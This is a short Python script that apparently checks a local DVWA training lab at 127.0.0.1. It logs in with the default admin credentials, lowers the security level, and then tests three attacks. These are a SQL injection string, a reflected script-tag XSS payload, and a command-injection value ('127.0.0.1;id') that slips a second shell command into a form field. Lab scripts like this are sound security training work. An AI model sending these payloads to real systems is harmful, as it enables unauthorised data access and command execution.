"""DVWA probe: sqli/xss_r/exec, localhost only."""
def main():
    import urllib.request,urllib.parse,http.cookiejar,re,sys
    cj=http.cookiejar.CookieJar(); op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    base="http://127.0.0.1:8082"
    def get(p): return op.open(base+p,timeout=5).read().decode(errors="ignore")
    def post(p,d): return op.open(base+p,data=urllib.parse.urlencode(d).encode(),timeout=5).read().decode(errors="ignore")
    html=get("/setup.php"); tok=re.search(r"name=.user_token. value=.([a-f0-9]+).",html)
    post("/setup.php",{"create_db":"Create / Reset Database","user_token":tok.group(1)})
    html=get("/login.php"); tok=re.search(r"name=.user_token. value=.([a-f0-9]+).",html)
    post("/login.php",{"username":"admin","password":"password","Login":"Login","user_token":tok.group(1)})
    html=get("/security.php"); tok=re.search(r"name=.user_token. value=.([a-f0-9]+).",html)
    post("/security.php",{"security":"low","seclev_submit":"Submit","user_token":tok.group(1)})
    sqli="First name" in get("/vulnerabilities/sqli/?id=1%27+OR+%271%27%3D%271&Submit=Submit")
    xss="alert(1)" in get("/vulnerabilities/xss_r/?name=%3Cscript%3Ealert(1)%3C/script%3E")
    exec_hit="uid=" in post("/vulnerabilities/exec/",{"ip":"127.0.0.1;id","Submit":"Submit"})
    print("sqli",sqli,"xss_r",xss,"exec",exec_hit)
    sys.exit(0 if sqli and xss and exec_hit else 1)
if __name__=="__main__":
    main()
